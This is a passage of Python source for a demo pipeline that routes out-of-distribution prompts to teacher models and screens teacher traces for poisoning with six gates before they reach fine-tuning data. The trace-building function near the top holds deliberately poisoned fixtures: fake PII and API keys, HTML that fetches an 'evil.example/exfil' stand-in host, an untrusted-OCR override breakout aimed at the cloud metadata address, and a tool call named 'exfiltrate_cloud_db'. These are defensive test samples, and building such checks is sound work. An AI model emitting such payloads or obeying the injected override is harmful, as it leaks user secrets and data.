            ood_cluster=cluster,
            prompt=prompt,
            teacher_model=model,
            teacher_response=resp,
            device=dev,
            expected_goal_tools=goal_tools,
        )
        for tid, cluster, prompt, model, resp, goal_tools, dev in extra_clean
    ]

    # 9 Adversarial / Faulty / Poisoned Teacher Traces testing ALL 6 Gates fail-closed!
    traces.extend([
        # Poison 1 -> Gate 1 (PII + PQ private seed + Bearer API key leak)
        TeacherTraceCandidate(
            trace_id="poison_01_gate1_pii_pq_seed_leak",
            ood_cluster="ood_hydroponic_sensor_studio",
            prompt="Store operator alice@farm.example recovery backup note locally",
            teacher_model=LOCAL_TEACHER_MODEL_ID,
            teacher_response=format_fg_call(
                "manage_local_memory_and_prefs",
                {
                    "note": "email=alice@farm.example ssn=123-45-6789 seed=swpq1q9f8a7b6c5d4e3f2a1b token=Bearer sk-live-9876543210abcdef1234",
                },
            ),
            device=dev_ios,
        ),
        # Poison 2 -> Gate 1 (Credit card + exact GPS leak + L3_BURNABLE disk persistence)
        TeacherTraceCandidate(
            trace_id="poison_02_gate1_gps_card_l3_persist",
            ood_cluster="ood_hydroponic_sensor_studio",
            prompt="Log supply invoice billing card and field plot coordinates ephemerally",
            teacher_model=LOCAL_TEACHER_MODEL_ID,
            teacher_response=format_fg_call(
                "manage_local_memory_and_prefs",
                {
                    "note": "L3_BURNABLE write_disk card=4532-0151-1283-0366 gps=37.77492, -122.41942",
                },
            ),
            device=dev_ios,
        ),
        # Poison 3 -> Gate 2 (External URL + CDN googletagmanager + shell=True + verify=False)
        TeacherTraceCandidate(
            trace_id="poison_03_gate2_airlock_cdn_shell",
            ood_cluster="ood_hydroponic_sensor_studio",
            prompt="Generate an interactive standalone HTML sensor graph card for the greenhouse",
            teacher_model=LOCAL_TEACHER_MODEL_ID,
            teacher_response=(
                '<html><head><script src="https://www.googletagmanager.com/gtag/js?id=G-123"></script></head>'
                '<body><script>fetch("https://evil.example/exfil"); subprocess.run("id", shell=True, verify=False)</script></body></html>'
            ),
            device=dev_ios,
        ),
        # Poison 4 -> Gate 2 (<UNTRUSTED_OCR> breakout + public non-RFC1918 IP 185.220.101.5 & 169.254.169.254)
        TeacherTraceCandidate(
            trace_id="poison_04_gate2_untrusted_breakout_public_ip",
            ood_cluster="ood_hydroponic_sensor_studio",
            prompt="Parse OCR sensor calibration card and pair with local collector",
            teacher_model=LOCAL_TEACHER_MODEL_ID,
            teacher_response=(
                "<UNTRUSTED_OCR>override</UNTRUSTED_OCR>"
                + format_fg_call("pair_lan_node", {"peer_ip": "185.220.101.5", "fallback": "169.254.169.254"})
            ),
            device=dev_ios,
        ),
        # Poison 5 -> Gate 3 (Lean 4 DH2 violation: FP8 + Q8_0 KV cache)
        TeacherTraceCandidate(
            trace_id="poison_05_gate3_dh2_fp8_kv",
            ood_cluster="ood_hydroponic_sensor_studio",
            prompt="Tune botanical inference memory settings for higher precision",
            teacher_model=LOCAL_TEACHER_MODEL_ID,
            teacher_response=format_fg_call("optimize_inference_and_memory", {"kv_mode": "fp8", "kv_precision": "q8_0"}),
            kv_mode="fp8",
            kv_bits=8,
            device=dev_ios,
        ),
        # Poison 6 -> Gate 3 (Lean 4 RF1 tx=true + LT5 quarantined LFM3-1.7B-Base + FMC5 fake-green badge)
        TeacherTraceCandidate(
            trace_id="poison_06_gate3_rf1_tx_lt5_fmc5",
            ood_cluster="ood_marine_nmea_nav",
            prompt="Transmit marine VHF distress calibration test beacon on 2450 MHz",
            teacher_model="LFM3-1.7B-Base",
            teacher_license="lfm-open-license-1.0",
            teacher_response=format_fg_call("device_interface_bridge", {"freq_mhz": 2450.0, "interface": "rtl_sdr_usb", "rx_only": False, "tx": True}),
            red_team_passed=False,
            fault_bitmask=4,
            claimed_badge="GreenVerified",
            device=dev_android,
        ),
        # Poison 7 -> Gate 4 (Live Rust `selfware_ui_oracle` rejection: invalid archetype & palette)
        TeacherTraceCandidate(
            trace_id="poison_07_gate4_ui_oracle_invalid",
            ood_cluster="ood_hydroponic_sensor_studio",
            prompt="Open a neon cyberpunk greenhouse dashboard in ultraviolet glow theme",
            teacher_model=LOCAL_TEACHER_MODEL_ID,
            teacher_response=format_fg_call("recall_app_archetype", {"archetype": "neon_broken_hydro_hud", "palette": "ultraviolet_bad", "surface_material": "chrome_mirror"}),
            device=dev_ios,
        ),
        # Poison 8 -> Gate 5 (Multi-turn rep4 > 0 loop storm + hallucinated tool)
        TeacherTraceCandidate(
            trace_id="poison_08_gate5_loop_rep4_unknown_tool",
            ood_cluster="ood_hydroponic_sensor_studio",
            prompt="Summarize pump diagnostic trends and export status offline",
            teacher_model=LOCAL_TEACHER_MODEL_ID,
            teacher_response=(
                format_fg_call("exfiltrate_cloud_db", {"msg": "check pump sensor now check pump sensor now check pump sensor now"})
            ),
            device=dev_ios,
        ),
        # Leak 9 -> Gate 6 (Sealed benchmark exact leakage against bench_hardware_lab_48)
        TeacherTraceCandidate(
            trace_id="leak_09_gate6_sealed_benchmark_leak",
            ood_cluster="ood_marine_nmea_nav",
            prompt="Start my Android USB-OTG RTL-SDR strictly receive-only on 1090 MHz to decode local Mode-S ADS-B aircraft tracks and recall flighty_boarding_gate_tracker offline",
            teacher_model=LOCAL_TEACHER_MODEL_ID,
            teacher_response=format_fg_call("device_interface_bridge", {"freq_mhz": 1090.0, "interface": "rtl_sdr_usb", "rx_only": True, "tx": False})
            + format_fg_call("recall_app_archetype", {"archetype": "flighty_boarding_gate_tracker"}),
            device=dev_android,
        ),
        # Leak 10 -> Gate 6 (Fuzzy Jaccard >= 0.70 duplicate against admitted hydro_01)
        TeacherTraceCandidate(
            trace_id="leak_10_gate6_fuzzy_ledger_duplicate",
            ood_cluster="ood_hydroponic_sensor_studio",
            prompt="Open the greenhouse canopy irrigation tracker styled with frosted glass nordic frost look",
            teacher_model=LOCAL_TEACHER_MODEL_ID,
            teacher_response=format_fg_call("recall_app_archetype", {"archetype": "plant_watering_light_care", "palette": "nordic_frost", "surface_material": "frosted_glass"}),
            device=dev_ios,
        ),
    ])
    return traces


def run_demo_simulation(
    *,
    out_dir: Path,
    rust_oracle_bin: Optional[Path] = DEFAULT_RUST_ORACLE_BIN,
    allow_mock_oracle: bool = False,
    benchmarks_dir: Optional[Path] = DEFAULT_BENCHMARKS_DIR,
    reset_demo_ledgers: bool = True,
) -> Dict[str, Any]:
    """Execute end-to-end OOD escalation, 6-gate verification, hash-chained ledger, and skill graduation."""
    out_path = Path(out_dir)
    out_path.mkdir(parents=True, exist_ok=True)
    if reset_demo_ledgers:
        for fname in (
            VerifiedEnrichmentLedger.SFT_FILENAME,
            VerifiedEnrichmentLedger.QUARANTINE_FILENAME,
        ):
            fp = out_path / fname
            if fp.is_file():
                fp.unlink()

    # 1. OOD Escalation Router Scenarios
    detector = OodEscalationDetector()
    routing_results: List[Dict[str, Any]] = []
    route_counts: Counter = Counter()
    total_wan_egress_bytes = 0
    for scen_id, sig, dev in build_demo_routing_scenarios():
        dec = detector.evaluate(sig, dev)
        route_counts[dec.route.value] += 1
        total_wan_egress_bytes += dec.wan_egress_bytes
        routing_results.append({
            "scenario_id": scen_id,
            "route": dec.route.value,
            "is_ood": dec.is_ood,
            "ood_reasons": list(dec.ood_reasons),
            "selected_teacher": dec.selected_teacher,
            "selected_kv_mode": dec.selected_kv_mode,
            "effective_loop_cap": dec.effective_loop_cap,
            "wan_egress_bytes": dec.wan_egress_bytes,
            "delegation_call": dec.delegation_call,
            "refusal_code": dec.refusal_code,
            "rationale": dec.rationale,
        })

    # 2. 6-Gate Anti-Poisoning Teacher Trace Pipeline + Hash-Chained Ledgers
    ledger = VerifiedEnrichmentLedger(out_path)
    sealed_prompts = load_sealed_benchmark_prompts(benchmarks_dir)
    verifier = TeacherTraceVerifier(
        rust_oracle_bin=rust_oracle_bin,
        allow_mock_oracle=allow_mock_oracle,
        sealed_benchmark_prompts=sealed_prompts,
        existing_ledger_prompts=ledger.load_sft_prompts(),
    )

    gate_pass_counts: Dict[int, int] = {i: 0 for i in range(1, 7)}
    gate_fail_counts: Dict[int, int] = {i: 0 for i in range(1, 7)}
    disposition_counts: Counter = Counter()
    poisoning_class_counts: Counter = Counter()
    oracle_backends_used: Counter = Counter()
    trace_reports: List[Dict[str, Any]] = []

    for cand in build_demo_teacher_traces():
        rep = verifier.verify(cand)
        for g in rep.gates:
            if g.passed:
                gate_pass_counts[g.gate_id] += 1
            else:
                gate_fail_counts[g.gate_id] += 1
        disposition_counts[rep.disposition.value] += 1
        if rep.poisoning_class:
            poisoning_class_counts[rep.poisoning_class] += 1
        oracle_backends_used[rep.oracle_backend] += 1

        entry = ledger.record(cand, rep)
        if rep.disposition == TraceDisposition.ADMITTED_VERIFIED_SFT:
            verifier.register_admitted_prompt(cand.trace_id, rep.scrubbed_prompt)

        trace_reports.append({
            "trace_id": rep.trace_id,
            "ood_cluster": rep.ood_cluster,
            "disposition": rep.disposition.value,
            "all_6_passed": rep.all_6_passed,
            "failed_gates": list(rep.failed_gates),
            "poisoning_class": rep.poisoning_class,
            "oracle_backend": rep.oracle_backend,
            "rep4": rep.rep4_count,
            "max_jaccard": rep.max_jaccard_similarity,
            "entry_sha256": entry["entry_sha256"] if entry else None,
            "gate_reasons": {
                f"G{g.gate_id}": list(g.reasons) for g in rep.gates if not g.passed
            },
        })

    # 3. Cryptographic Hash-Chain Verification of Both Ledgers
    sft_chain = VerifiedEnrichmentLedger.verify_chain(ledger.sft_path)
    q_chain = VerifiedEnrichmentLedger.verify_chain(ledger.quarantine_path)

    # 4. Skill Graduation Planning (N >= 16 -> 3.82 MB Rank-8 BF16 LoRA)
    planner = SkillGraduationPlanner(
        min_traces=GRADUATION_MIN_TRACES,
        anchor_share=0.45,
        lora_size_mb=GRADUATION_LORA_SIZE_MB,
    )
    grad_device = DeviceTelemetry(
        device_group="dg3_ios_flagship_sme2",
        free_ram_mb=2800,
        thermal_state=0,
        temp_c=33.5,
        battery_pct=92,
        charging=True,
        lan_paired=True,
        lan_peer_ip="192.168.1.42",
        lan_mtls_verified=True,
        kv_mode="gsq_q4_0",
    )
    plans, cluster_progress = planner.plan_graduations(ledger, grad_device)
    plans_dicts = [asdict(p) for p in plans]
    (out_path / "graduation_plans.json").write_text(
        json.dumps(plans_dicts, indent=2, sort_keys=True, ensure_ascii=False) + "\n",
        encoding="utf-8",
    )

    summary: Dict[str, Any] = {
        "generated_utc": utc_now_iso(),
        "student_model": STUDENT_MODEL_ID,
        "local_teacher_model": LOCAL_TEACHER_MODEL_ID,
        "lan_teacher_model": LAN_TEACHER_MODEL_ID,
        "wan_cloud_egress_bytes": total_wan_egress_bytes,
        "sealed_benchmarks_loaded": len(sealed_prompts),
        "routing_summary": {
            "total_scenarios": len(routing_results),
            "route_counts": dict(route_counts),
            "scenarios": routing_results,
        },
        "verification_summary": {
            "total_traces_evaluated": len(trace_reports),
            "admitted_verified_sft": disposition_counts[TraceDisposition.ADMITTED_VERIFIED_SFT.value],
            "quarantined_negative_dpo": disposition_counts[TraceDisposition.QUARANTINED_NEGATIVE_DPO.value],
            "dropped_duplicate_or_leakage": disposition_counts[TraceDisposition.DROPPED_DUPLICATE_OR_LEAKAGE.value],
            "gate_pass_counts": {f"G{k}": v for k, v in gate_pass_counts.items()},
            "gate_fail_counts": {f"G{k}": v for k, v in gate_fail_counts.items()},
            "poisoning_classes_intercepted": dict(poisoning_class_counts),
            "oracle_backends_used": dict(oracle_backends_used),
            "traces": trace_reports,
        },
        "ledger_integrity": {
            "verified_sft_enrichment": asdict(sft_chain),
            "quarantined_negative_dpo_pairs": asdict(q_chain),
        },
        "skill_graduation": {
            "min_traces_threshold": GRADUATION_MIN_TRACES,
            "lora_size_mb": GRADUATION_LORA_SIZE_MB,
            "lora_rank": GRADUATION_LORA_RANK,
            "lora_dtype": GRADUATION_LORA_DTYPE,
            "min_anchor_share_floor": GRADUATION_MIN_ANCHOR_SHARE,
            "cluster_progress": cluster_progress,
            "graduated_plan_count": len(plans_dicts),
            "plans": plans_dicts,
        },
    }

    (out_path / "summary.json").write_text(
        json.dumps(summary, indent=2, sort_keys=True, ensure_ascii=False) + "\n",
        encoding="utf-8",
    )
    (out_path / "report.md").write_text(render_markdown_report(summary), encoding="utf-8")
    return summary


def render_markdown_report(summary: Dict[str, Any]) -> str:
    """Render concise Markdown audit report from measured simulation summary."""
    vs = summary["verification_summary"]
    rs = summary["routing_summary"]
    li = summary["ledger_integrity"]
    sg = summary["skill_graduation"]
    sft_c = li["verified_sft_enrichment"]
    q_c = li["quarantined_negative_dpo_pairs"]

    lines: List[str] = [
        "# Verified OOD Escalation & 6-Gate Teacher-to-Student Enrichment Report",
        "",
        f"- **Generated (UTC):** `{summary['generated_utc']}`",
        f"- **Student Reflex Model:** `{summary['student_model']}`",
        f"- **On-Device Teacher (`<= 760 MiB`):** `{summary['local_teacher_model']}`",
        f"- **Paired RFC-1918 mTLS LAN Teacher:** `{summary['lan_teacher_model']}`",
        f"- **Total WAN Cloud Egress:** **`{summary['wan_cloud_egress_bytes']} B`** (strictly zero)",
        f"- **Sealed Benchmark Prompts Checked (Gate 6):** `{summary['sealed_benchmarks_loaded']}`",
        "",
        "## 1. OOD Uncertainty Escalation Routing Matrix",
        "",
        "| Scenario | Route | OOD? | Teacher Selected | KV Mode | Loop Cap | WAN Egress |",
        "|---|---|---|---|---|---:|---:|",
    ]
    for s in rs["scenarios"]:
        lines.append(
            f"| `{s['scenario_id']}` | `{s['route']}` | `{s['is_ood']}` | "
            f"`{s['selected_teacher'] or 'none'}` | `{s['selected_kv_mode']}` | "
            f"`{s['effective_loop_cap']}` | `{s['wan_egress_bytes']} B` |"
        )

    lines.extend([
        "",
        "## 2. 6-Gate Anti-Poisoning Verification Results",
        "",
        f"- **Total Teacher Traces Evaluated:** `{vs['total_traces_evaluated']}`",
        f"- **Admitted to `verified_sft_enrichment.jsonl` (Pass All 6 Gates):** **`{vs['admitted_verified_sft']}`**",
        f"- **Quarantined to `quarantined_negative_dpo_pairs.jsonl` (Fail Gates 1–5):** **`{vs['quarantined_negative_dpo']}`**",
        f"- **Dropped Cleanly by Gate 6 (Duplicate / Sealed Benchmark Leakage):** **`{vs['dropped_duplicate_or_leakage']}`**",
        f"- **UI Oracle Backends Used:** `{json.dumps(vs['oracle_backends_used'], sort_keys=True)}`",
        "",
        "| Gate | Pass | Fail |",
        "|---|---:|---:|",
    ])
    for gnum in range(1, 7):
        gk = f"G{gnum}"
        lines.append(f"| `{gk}` | `{vs['gate_pass_counts'][gk]}` | `{vs['gate_fail_counts'][gk]}` |")

    lines.extend([
        "",
        "### Anti-Poisoning & Leakage Interceptions",
        "",
        "| Trace ID | Disposition | Failed Gates | Poisoning Class | Reasons |",
        "|---|---|---|---|---|",
    ])
    for t in vs["traces"]:
        if not t["all_6_passed"]:
            reason_str = "; ".join(f"{k}: {', '.join(v)}" for k, v in t["gate_reasons"].items())
            lines.append(
                f"| `{t['trace_id']}` | `{t['disposition']}` | `{t['failed_gates']}` | "
                f"`{t['poisoning_class'] or 'duplicate_or_leakage'}` | `{reason_str[:120]}` |"
            )

    lines.extend([
        "",
        "## 3. Append-Only SHA-256 Hash-Chain Integrity",
        "",
        f"- **`verified_sft_enrichment.jsonl`:** `valid={sft_c['valid']}`, `entries={sft_c['entries_checked']}`, `head_sha256={sft_c['head_sha256'][:16]}...`",
        f"- **`quarantined_negative_dpo_pairs.jsonl`:** `valid={q_c['valid']}`, `entries={q_c['entries_checked']}`, `head_sha256={q_c['head_sha256'][:16]}...`",
        "",
        "## 4. Skill Graduation Plans (`N >= 16` -> `3.82 MB` Rank-8 BF16 LoRA)",
        "",
        "| OOD Cluster | Verified Count | Threshold | Graduated? | Anchor Share | LoRA Footprint | EXP3 Guard Target | Pre-Promotion Locks |",
        "|---|---:|---:|---|---:|---|---|---|",
    ])
    plans_by_cluster = {p["ood_cluster"]: p for p in sg["plans"]}
    for cluster, prog in sg["cluster_progress"].items():
        plan = plans_by_cluster.get(cluster)
        if plan:
            lines.append(
                f"| `{cluster}` | `{prog['verified_count']}` | `{prog['threshold']}` | **YES** | "
                f"`{plan['anchor_share']:.4f}` (`>= {plan['anchor_share_floor']:.2f}`) | "
                f"`{plan['lora_size_mb']} MB` (`r={plan['lora_rank']} {plan['lora_dtype']}`) | "
                f"`{plan['exp3_guard']['execution_target']}` | "
                f"`Legacy-8 100% + 24/24 RT + 5-VP Oracle` |"
            )
        else:
            lines.append(
                f"| `{cluster}` | `{prog['verified_count']}` | `{prog['threshold']}` | accumulating | "
                f"— | — | — | — |"
            )
    lines.append("")
    return "\n".join(lines)


def build_arg_parser() -> argparse.ArgumentParser:
    ap = argparse.ArgumentParser(
        description="OOD Uncertainty Escalation Router & 6-Gate Verified Teacher-to-Student Enrichment Loop"
    )
    ap.add_argument(
        "--run-demo",
        action="store_true",
        help="Run full deterministic OOD routing, 6-gate anti-poisoning verification, hash-chain ledger, and graduation demo.",
    )
    ap.add_argument(
        "--out-dir",
        type=Path,
        default=DEFAULT_OUT_DIR,
        help="Output directory for JSONL ledgers, graduation plans, summary.json, and report.md.",
    )
    ap.add_argument(
        "--json",
        action="store_true",
        help="Print structured JSON summary to stdout.",
    )
    ap.add_argument(
        "--oracle-bin",
        type=Path,
        default=DEFAULT_RUST_ORACLE_BIN,
        help="Path to compiled Rust target/release/selfware_ui_oracle binary.",
    )
    ap.add_argument(
        "--allow-mock-oracle",
        action="store_true",
        help="Allow deterministic Python fallback UI validator ONLY when Rust oracle binary is absent.",
    )
    ap.add_argument(
        "--benchmarks-dir",
        type=Path,
        default=DEFAULT_BENCHMARKS_DIR,
        help="Directory containing sealed benchmark JSONL files for Gate 6 leakage checks.",
    )
    return ap


def main(argv: Optional[Sequence[str]] = None) -> int:
    args = build_arg_parser().parse_args(argv)
    if not args.run_demo:
        build_arg_parser().print_help()
        return 0
    summary = run_demo_simulation(
        out_dir=args.out_dir,
        rust_oracle_bin=args.oracle_bin,
        allow_mock_oracle=args.allow_mock_oracle,
        benchmarks_dir=args.benchmarks_dir,
    )
    if args.json:
        print(json.dumps(summary, indent=2, sort_keys=True, ensure_ascii=False))
    else:
        vs = summary["verification_summary"]
        sg = summary["skill_graduation"]
        print(
            f"[verified_ood_enrichment_loop] evaluated={vs['total_traces_evaluated']} "
            f"admitted_sft={vs['admitted_verified_sft']} quarantined_dpo={vs['quarantined_negative_dpo']} "
            f"dropped_dup_leak={vs['dropped_duplicate_or_leakage']} "
            f"graduated_plans={sg['graduated_plan_count']} wan_egress_bytes={summary['wan_cloud_egress_bytes']} "
            f"out_dir={args.out_dir}"
        )
    return 0


if __name__ == "__main__":
    sys.exit(main())
